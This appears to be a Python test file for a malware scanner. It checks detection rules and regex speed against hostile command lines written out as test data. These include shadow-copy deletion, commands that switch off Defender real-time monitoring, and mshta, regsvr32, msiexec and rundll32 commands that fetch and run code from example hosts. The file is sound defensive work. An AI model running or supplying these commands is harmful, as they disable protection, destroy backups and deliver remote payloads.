# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Script and command rules: text that made a rule run for hours, forms of known tricks that no rule knew, and script
types that were never read. Everything here is text rated in memory or harmless files in a temporary folder; nothing is
run, and the addresses are documentation addresses. Telling words are put together from pieces."""
import io
import os
import re
import tarfile
import time
import unittest
import zipfile
from unittest import mock

from tests import _env
import engine as E
import syscheck as S
from tests.test_commands import finding, rate

CH, CHS = '[ch' 'ar]', '[ch' 'ar[]]'
PSH, MSH, RUN32, REGS, MSX = 'power' 'shell', 'msh' 'ta', 'rundll' '32', 'regsvr' '32', 'msi' 'exec'
SHADOW, MONITOR = 'Win32_Shadow' 'Copy', 'DisableRealtime' 'Monitoring'
POLICY = r'"HKLM\SOFTWARE\Policies\Microsoft\Windows Def' r'ender\Real-Time Protection"'
AV_OFF, NO_BACKUP, LOGINS = E.SCRIPT_RULES[2][1], E.SCRIPT_RULES[4][1], E.SCRIPT_RULES[6][1]
FROM_AFAR = E.COMMAND_RULES[-1][1]
WEB = 'https://files.example.com/'


def script(text, name='a.ps1', data=None):
    r = E.new_result(name)
    E.analyze_blob(r, name, text.encode() if data is None else data, E.new_ctx(), 0)
    return E.finalize(r)


def reasons(r):
    return [t for p, t, h in r['reasons'] if p > 0]


def lnk(text):
    return b'L\x00\x00\x00\x01\x14\x02\x00' + b'\x00' * 68 + text.encode('utf-16-le')


class NoFreeze(unittest.TestCase):
    """One search holds up every other thread of Ellis, so no text may make a rule slow."""

    def quick(self, limit, what, *a):
        t = time.perf_counter()
        out = what(*a)
        self.assertLess(time.perf_counter() - t, limit, str(a)[:60])
        return out

    def test_a_character_word_and_many_spaces(self):
        for word in (CH, CHS, CH + ' (', CHS + '('):
            text = word + ' ' * 30000
            with self.subTest(word):
                self.quick(3, E.unbuild_strings, text)
                self.quick(3, E.obfuscation_checks, E.new_result('a.ps1'), text)

    def test_the_same_in_a_script_a_page_and_a_command(self):
        for name in ('a.js', 'a.ps1', 'a.html'):
            with self.subTest(name):
                self.quick(5, script, 'x ' + CH + ' ' * 25000 + 'y', name)
        self.quick(5, rate, 'cmd /k ' + CH + ' ' * 25000)

    def test_spaced_bracketed_and_hex_codes_are_still_read(self):
        for text in (CH + '105+' + CH + '101', CH + ' 105 + ' + CH + '  101', CH + '(105)+' + CH + ' ( 101)',
                     CH + '0x69+' + CH + '\t(\t0x65)', CHS + '(105,101)', CHS + ' ( 0x69 , 0x65 )', CHS + ' 105,101'):
            self.assertEqual(E.unbuild_strings(text), "'ie'", text)
        r = E.new_result('a.ps1')
        E.obfuscation_checks(r, (CH + ' ( 0x41) ') * 15)
        self.assertEqual(len(r['reasons']), 1)
        r = E.new_result('a.ps1')
        E.obfuscation_checks(r, (CH + ' ( 0x41) ') * 14)
        self.assertEqual(r['reasons'], [])

    def test_a_shortcut_padded_with_spaces(self):
        r = E.new_result('a.lnk')
        self.quick(4, E.analyze_lnk, r, lnk('cmd ' * 60 + ' ' * 250000))
        self.assertTrue(any('padded' in x for x in reasons(r)), r['reasons'])

    def test_a_shortcut_full_of_the_word(self):
        self.quick(3, E.analyze_lnk, E.new_result('a.lnk'), (b'L\x00\x00\x00\x01\x14\x02\x00' + b'cmd ' * 500000))

    def test_padding_changes_no_rating(self):
        def points(text):
            r = E.new_result('a.lnk')
            E.analyze_lnk(r, lnk(text))
            return {t: p for p, t, h in r['reasons']}
        runs = 'shortcut that runs a command line instead of opening a file'
        for gap in (' ', ' ' * 90, ' ' * 700, '\t' * 700):
            self.assertEqual(points(r'C:\Windows\System32\cmd.exe' + gap + '/c start notes.txt').get(runs), 35)
            self.assertEqual(points('C:\\Windows\\' + PSH + '.exe' + gap + r'-File C:\Scripts\backup.ps1 | more').get(runs), 35)
        # an ordinary shortcut to one's own script stays Low, but not when its command is pushed out of view
        own = 'C:\\Windows\\' + PSH + '.exe{}-File "C:\\Scripts\\backup.ps1"'
        self.assertNotIn(runs, points(own.format(' ')))
        self.assertEqual(points(own.format(' ' * 700)).get(runs), 35)

    def test_new_patterns_take_time_in_step_with_the_text(self):
        pats = []

        def walk(rx):
            if isinstance(rx, tuple):
                for x in rx:
                    walk(x)
            else:
                pats.extend([p.pattern for p in rx.plain] if isinstance(rx, E.Near) else [rx])
        for i in (2, 4, 6):
            walk(E.SCRIPT_RULES[i][2])
        walk(E.COMMAND_RULES[-1][2])
        pats += [E._AHK_WINDOW.pattern, E._WEB_OBJECT.pattern, E._HOTKEY_TEXT.pattern]
        parts = ['a', ' ', '\n', '(', '[', '"', '\\', '\\\\a', '\\\\h@80\\', '-d 1 ', '/d 1 /v ', '@80', '-/', '/i ', '-',
                 SHADOW.lower() + ' ', MONITOR.lower() + ' ', MONITOR.lower() + ':', 'ahk_exe ', MSH + ' ', RUN32 + ' /s ',
                 SHADOW.lower() + ' | % { ', '| % {', 'win ', 'press ', '% ', 'local state ', 'remove-ciminstance ', 'set-mppreference -disable']
        for p in dict.fromkeys(pats):
            rx = re.compile(p)
            for part in parts:
                n = 200000 // len(part)
                self.quick(3, lambda: sum(1 for _ in rx.finditer(part * n)))
                self.quick(3, lambda: sum(1 for _ in rx.finditer(part + ' ' * 200000)))


class SnapshotsAndDefender(unittest.TestCase):
    def check(self, text, why, there=True):
        for r in (script(text, 'a.ps1'), script(text, 'a.bat'), rate(text)):
            (self.assertIn if there else self.assertNotIn)(why, reasons(r), text)

    def test_snapshots_deleted_as_objects(self):
        get, item = 'Get-Wmi' 'Object ', '$_.Del' 'ete()'
        for text in (get + SHADOW + ' | ForEach-Object { ' + item + '; }', get + SHADOW + '|%{' + item + '}',
                     'Get-CimInstance ' + SHADOW + ' | Remove-Cim' 'Instance', 'gwmi ' + SHADOW + ' | Remove-Wmi' 'Object',
                     '(gwmi ' + SHADOW + ').Del' 'ete()', 'gwmi ' + SHADOW + ' | % Del' 'ete',
                     'Remove-Cim' 'Instance -Query "select * from ' + SHADOW + '"',
                     'gwmi ' + SHADOW + ' | % { $id = $_.ID; ' + item + ' }',
                     'gcim ' + SHADOW + ' -Filter "Volume=1" | rc' 'im'):
            self.check(text, NO_BACKUP)
        self.assertIsNotNone(finding(PSH + ' -c "' + get + SHADOW + ' | ForEach-Object { ' + item + ' }"'))

    def test_snapshots_deleted_over_several_lines(self):
        query = 'Set found = wmi.ExecQuery("Select * From ' + SHADOW + '")\nFor Each x In found\n'
        for text, name in (('gwmi ' + SHADOW + ' | ForEach-Object {\r\n    $_.Del' 'ete()\r\n}', 'a.ps1'),
                           ('Get-Wmi' 'Object ' + SHADOW + ' | % {\n\t$_.Del' 'ete(); }', 'a.ps1'),
                           (query + '  x.Del' 'ete_\nNext', 'a.vbs')):
            self.assertIn(NO_BACKUP, reasons(script(text, name)), text)
        for text, name in ((query + '  If x.ID = mine Then x.Delete_\nNext', 'a.vbs'),
                           (query + '  WScript.Echo x.ID\nNext\nlog.Delete_Old', 'a.vbs'),
                           ('gwmi ' + SHADOW + ' | % {\n  $_.ID\n}\n$log | % {\n $_.Delete()\n}', 'a.ps1'),
                           ('gwmi ' + SHADOW + ' | ? { $_.ID -eq $mine } | % {\n  $_.Delete()\n}', 'a.ps1')):
            self.assertNotIn(NO_BACKUP, reasons(script(text, name)), text)

    def test_looking_at_snapshots_is_not_deleting_them(self):
        for text in ('Get-CimInstance ' + SHADOW + ' | Select-Object ID, InstallDate',
                     '(Get-CimInstance ' + SHADOW + ').Count\n$log.Delete()',
                     '$c = [wmiclass]"' + SHADOW + '"; $c.Create("C:\\", "ClientAccessible")',
                     # a backup script clearing up the one snapshot it made
                     'gwmi ' + SHADOW + ' | ? { $_.ID -eq $mine } | % { $_.Delete() }',
                     '(gwmi ' + SHADOW + ' -Filter "ID=\'$mine\'").Delete()',
                     'const c = "' + SHADOW + '", m = new Map(); m.delete(c)'):
            self.check(text, NO_BACKUP, False)

    def test_monitoring_switched_off(self):
        add = 'reg add ' + POLICY
        for text in ('Set-MpPreference -' + MONITOR + ':$true', 'Set-MpPreference -' + MONITOR + ' : $true',
                     'Set-MpPreference -' + MONITOR + ' $true', 'Set-MpPreference -' + MONITOR + ':1',
                     add + ' /v ' + MONITOR + ' /t REG_DWORD /d 1 /f', add + ' /v "' + MONITOR + '" /d 0x1 /t REG_DWORD /f',
                     add + ' /t REG_DWORD /d 1 /v ' + MONITOR + ' /f', add + ' /v ' + MONITOR + ' /t REG_DWORD /d 0x00000001 /f',
                     'Set-ItemProperty -Path $p -Name ' + MONITOR + ' -Value 1 -Type DWord',
                     'New-ItemProperty $p -Value 1 -Name ' + MONITOR + ' -Force'):
            self.check(text, AV_OFF)
        self.assertIsNotNone(finding(PSH + ' Set-MpPreference -' + MONITOR + ':$true'))

    def test_monitoring_switched_on_or_only_read(self):
        add = 'reg add ' + POLICY
        for text in ('Set-MpPreference -' + MONITOR + ':$false', 'Set-MpPreference -' + MONITOR + ' $false',
                     'Set-MpPreference -' + MONITOR + ' 0', 'Set-MpPreference -' + MONITOR + ':0',
                     add + ' /v ' + MONITOR + ' /t REG_DWORD /d 0 /f', add + ' /v ' + MONITOR + ' /t REG_DWORD /d 0x0 /f',
                     add + ' /v ' + MONITOR + ' /t REG_DWORD /d 0 /f & reg add HKCU\\Software\\Tool /v On /d 1 /f',
                     'reg add HKCU\\Software\\Tool /v On /d 1 /f & reg query ' + POLICY + ' /v ' + MONITOR,
                     'reg delete ' + POLICY + ' /v ' + MONITOR + ' /f',
                     'Set-ItemProperty $p -Name ' + MONITOR + ' -Value 0', '(Get-MpPreference).' + MONITOR + ' -eq $true',
                     'if ($s.' + MONITOR + ') { "off" }'):
            self.check(text, AV_OFF, False)


class CodeFromAfar(unittest.TestCase):
    """Command lines whose tool fetches what it runs."""

    def test_reported(self):
        for cmd in (MSH + ' ' + WEB + 'a', MSH + '.exe "' + WEB + 'a.hta"', '"C:\\Windows\\System32\\' + MSH + '.exe" ' + WEB + 'a',
                    REGS + ' /s /n /u /i:' + WEB + 'a.sct scrobj.dll', REGS + ' -s -i:"' + WEB + 'a.sct" scrobj.dll',
                    MSX + ' /i ' + WEB + 'a.msi /qn', MSX + ' /qn /i ' + WEB + 'a.msi', MSX + ' /quiet /package "' + WEB + 'a.msi"',
                    MSX + '.exe -i ' + WEB + 'a.msi -q', MSX + ' /i "' + WEB + 'a.msi" /norestart /passive',
                    MSX + r' /i \\files.example.com@80\s\a.msi /quiet',
                    RUN32 + r' \\files.example.com\s\a.dll,Start', RUN32 + r' \\files.example.com@SSL\s\a,#1',
                    RUN32 + '.exe "\\\\203.0.113.5@8080\\s\\a.dll",#1', REGS + r' /s \\files.example.com\s\a.dll',
                    MSH + r' \\files.example.com@ssl@443\s\a.hta', MSH + r' "\\files.example.com\s\a.hta"',
                    r'cmd /c \\files.example.com@SSL\DavWWWRoot\s\a.bat', r'cmd.exe /c start "" "\\files.example.com@80\s\a b.exe"',
                    r'wscript \\files.example.com\DavWWWRoot\s\a.js', PSH + r' -File \\files.example.com@80\s\a.ps1'):
            r = rate(cmd)
            self.assertIn(FROM_AFAR, reasons(r), cmd)
            self.assertIn(finding(cmd), ('medium', 'high'), cmd)

    def test_everyday_commands_are_not(self):
        for cmd in (MSX + r' /i "C:\Users\me\Downloads\agent.msi" /qn SERVER=https://office.example.com/',
                    MSX + r' /i C:\a.msi /quiet /l*v C:\log.txt', MSX + r' /i \\office\software\a.msi /qn',
                    MSX + ' /x {00000000-0000-0000-0000-000000000000} /qn', MSX + ' /i ' + WEB + 'q/a.msi',
                    RUN32 + r' printui.dll,PrintUIEntry /in /n \\srv\p', RUN32 + r' printui.dll,PrintUIEntry /ga /n"\\srv\p"',
                    RUN32 + r'.exe C:\WINDOWS\system32\davclnt.dll,DavSetCookie office.example.com@SSL https://office.example.com/d',
                    RUN32 + ' url.dll,FileProtocolHandler https://example.com/', RUN32 + ' \\\\?\\C:\\Tools\\a.dll,Start',
                    REGS + r' /s "C:\Program Files\App\a.dll"', MSH + r' "C:\Program Files\App\help.hta"',
                    r'cmd /c \\office\netlogon\logon.bat', r'wscript \\office\netlogon\logon.vbs', r'cmd /c net use X: \\office\files',
                    r'cmd /c net use Z: \\dav.example.com@SSL\dav /persistent:yes',
                    r'cmd /c dir \\dav.example.com@SSL\DavWWWRoot\docs'):
            self.assertNotIn(FROM_AFAR, reasons(rate(cmd)), cmd)
            self.assertIsNone(finding(cmd), cmd)

    def test_a_script_that_mentions_them_is_rated_as_before(self):
        self.assertNotIn(FROM_AFAR, reasons(script('@echo off\r\n' + MSX + ' /i ' + WEB + 'a.msi /qn\r\n', 'a.bat')))

    def test_a_launcher_the_user_trusts_still_excuses_an_installer(self):
        self.addCleanup(S.set_trusted_launchers, '')
        S.set_trusted_launchers('Example Tools, Inc.')
        self.assertEqual(finding(MSX + ' /i ' + WEB + 'a.msi /qn', 'Example Tools, Inc.'), 'info')

    def test_run_box(self):
        for cmd in (RUN32 + r' \\files.example.com\s\a.dll,Start', RUN32 + r' \\files.example.com@SSL\s\a.dll,Start',
                    RUN32 + r' \\files.example.com@80\s\a,#1', r'cmd /c \\files.example.com@ssl@443\DavWWWRoot\a.bat',
                    MSX + ' /i ' + WEB + 'a.msi /qn'):
            level, why = S.runbox_risk(cmd)
            self.assertEqual(level, 'critical', cmd)
            self.assertIn(FROM_AFAR, why, cmd)
        self.assertIsNone(S.runbox_risk('notepad C:\\a.txt'))
        self.assertIsNone(S.runbox_risk(r'\\office\files'))
        self.assertEqual(S.runbox_risk('cmd /k ipconfig')[0], 'medium')


# what a harmless copy of a stealer's text would hold: names of files browsers keep
MARKS = 'x = "Login ' 'Data"\ny = "cookies.' 'sqlite"\n'


class MoreScriptTypes(unittest.TestCase):
    def setUp(self):
        self.d = _env.work_dir('types')

    def file(self, name, data, downloaded=False):
        p = os.path.join(self.d, name)
        with open(p, 'wb') as f:
            f.write(data)
        zone = {'ZoneId': '3', 'HostUrl': WEB} if downloaded else None
        with mock.patch.object(E, 'zone_info', lambda path: zone):
            r = E.analyze_file(p)
        self.assertFalse(r['error'], r['error'])
        return E.finalize(r)

    def zip(self, name, files, **more):
        b = io.BytesIO()
        with zipfile.ZipFile(b, 'w') as z:
            for n, d in files:
                z.writestr(n, d)
        return self.file(name, b.getvalue(), **more)

    def test_they_are_read_like_other_scripts(self):
        want = script(MARKS, 'a.mjs')
        self.assertIn(LOGINS, reasons(want))
        for ext in ('cjs', 'lua', 'au3', 'ahk'):
            r = script(MARKS, 'a.' + ext)
            self.assertEqual((r['kind'], r['score']), ('script', want['score']), ext)
            b = io.BytesIO()
            with zipfile.ZipFile(b, 'w') as z:
                z.writestr('app/run.' + ext, MARKS)
            self.assertTrue(any('run.' + ext in x for x in reasons(script('', 'tool.zip', b.getvalue()))), ext)
            self.assertIn(ext, E.INTERESTING_EXT)

    def test_an_ordinary_one_is_nothing_special(self):
        for ext in ('cjs', 'lua', 'au3', 'ahk'):
            self.assertNotIn(ext, E.DANGEROUS)
            r = self.zip('mod.zip', [(f'mod/{i}.{ext}', 'print("hello")\n') for i in range(3)])
            self.assertEqual((r['score'], r['verdict']), (0, 'No threats found'), r['reasons'])

    def test_code_that_says_local_state(self):
        for text in ('child.lua("local state = require(\'x\')")', "exec_lua('local state=1')"):
            self.assertEqual(script(text, 'a.lua')['score'], 0)
        for text in ('p = base .. "/Local ' 'State"', "open('Local " "State')", 'x\\Local ' 'State'):
            for ext in ('lua', 'cjs'):          # the list of a browser's profiles is in that file too
                self.assertEqual(script(text, 'a.' + ext)['score'], 0, text)
                self.assertIn(LOGINS, reasons(script(text + '\nk = s.os_crypt.encrypted' '_key', 'a.' + ext)), text)
            self.assertIn(LOGINS, reasons(script(text, 'a.py')), text)

    def test_everyday_autohotkey(self):
        text = ('req := ComObject("WinHttp.WinHttp' 'Request.5.1")\nreq.Open("GET", "https://api.example.com/weather")\n'
                '#HotIf WinActive("ahk_exe chrome.exe")\nMsgBox "One`ntwo`nthree"\n' + 'x := "a`nb`nc`nd`ne"\n' * 9)
        self.assertEqual(script(text, 'a.ahk')['score'], 0, script(text, 'a.ahk')['reasons'])
        text = ('$o = ObjCreate("winhttp.winhttp' 'request.5.1")\n$o.Open("GET", "' + WEB + 'setup.exe")\n'
                'ShellExecute(@TempDir & "\\setup.exe")\n')
        for ext in ('au3', 'ahk'):
            self.assertIn(E.SCRIPT_RULES[0][1], reasons(script(text, 'a.' + ext)), ext)

    def test_hotkeys_in_words_are_not_a_lure(self):
        lure = E.SCRIPT_RULES[12][1]
        for text in ('; Win+Right: next window\n; Win+Up: center it\n', '; Win + R reloads, Win+Enter opens a terminal\n',
                     '; press Ctrl+V to paste as plain text\nSend "{Enter}"\n'):
            for ext in ('ahk', 'au3', 'lua', 'cjs'):
                self.assertEqual(script(text, 'a.' + ext)['score'], 0, (ext, text))
        text = '; press Win+R, press Ctrl+V to paste it and press Enter\n'
        for name in ('a.html', 'a.js'):
            self.assertIn(lure, reasons(script(text, name)), name)

    def test_dressed_up_as_another_file(self):
        r = script('--%PDF-\n' + MARKS, 'a.lua')
        self.assertIn(LOGINS, reasons(r))

    def test_compiled_ones_are_not_called_clean(self):
        for name, data in (('a.jsc', b'\1' * 400), ('a.pyc', b'\2' * 400), ('a.lua', b'\x1bLJ\2' + b'\1' * 400),
                           ('a.lua', b'\x1bLua\x51' + b'\1' * 400), ('a.a3x', b'\3' * 400)):
            for r in (self.file(name, data, downloaded=True), self.zip('tool.zip', [('bin/' + name, data)], downloaded=True)):
                self.assertTrue(r['incomplete'], (name, r['path']))
                self.assertEqual(r['verdict'], 'Could not fully scan', name)
                self.assertLess(r['score'], 20)
                self.assertIn(name, r['details'].get('not checked', '') + str(r['reasons']))
        self.assertTrue(self.file('b.a3x', b'\3' * 400)['incomplete'])       # AutoIt's: wherever it came from
        big = self.zip('big.zip', [('main.jsc', b'\1' * (3 * E.MB))], downloaded=True)     # too large to be opened by name
        self.assertEqual(big['verdict'], 'Could not fully scan')

    def test_python_on_the_disk_stays_quiet(self):
        self.assertEqual(self.file('mod.pyc', b'\2' * 400)['verdict'], 'No threats found')
        self.assertEqual(self.zip('python313.zip', [('os.pyc', b'\2' * 400)])['verdict'], 'No threats found')
        r = self.zip('src.zip', [('app/a.py', 'print(1)\n'), ('app/__pycache__/a.cpython-313.pyc', b'\2' * 400)], downloaded=True)
        self.assertFalse(r['incomplete'], r['details'])

    def test_many_mod_files_do_not_push_a_program_out(self):
        b = io.BytesIO()
        with tarfile.open(fileobj=b, mode='w') as t:
            for name, data in [(f'm/{i}.lua', b'return 1\n') for i in range(230)] + [('m/run.bat', b'@echo off\r\n')]:
                ti = tarfile.TarInfo(name)
                ti.size = len(data)
                t.addfile(ti, io.BytesIO(data))
        seen, was = [], E.analyze_blob

        def take(room, size, name=''):                      # as if there were room for 200 of a kind
            k = room._of(name)
            k[0] += 1
            return k[0] <= 200
        with mock.patch.object(E, 'analyze_blob', lambda r, name, *a, **k: (seen.append(name), was(r, name, *a, **k))[1]):
            self.assertFalse(self.file('mod.tar', b.getvalue())['incomplete'])          # (small ones are all read)
            self.assertIn('m/run.bat', seen)
            seen.clear()
            with mock.patch.object(E._Room, 'take', take):
                r = self.file('mod.tar', b.getvalue())
        self.assertIn('m/run.bat', seen)
        self.assertTrue(r['incomplete'])                # and the files left out are not kept quiet
        # in a zip, the other files that can carry an attack still come before them
        seen.clear()
        with mock.patch.object(E, 'analyze_blob', lambda r, name, *a, **k: (seen.append(name), was(r, name, *a, **k))[1]):
            self.zip('mod.zip', [(f'm/{i}.lua', 'return 1\n') for i in range(5)] + [('m/page.html', '<p>x</p>')])
        self.assertLess(seen.index('m/page.html'), seen.index('m/0.lua'))


if __name__ == '__main__':
    unittest.main()
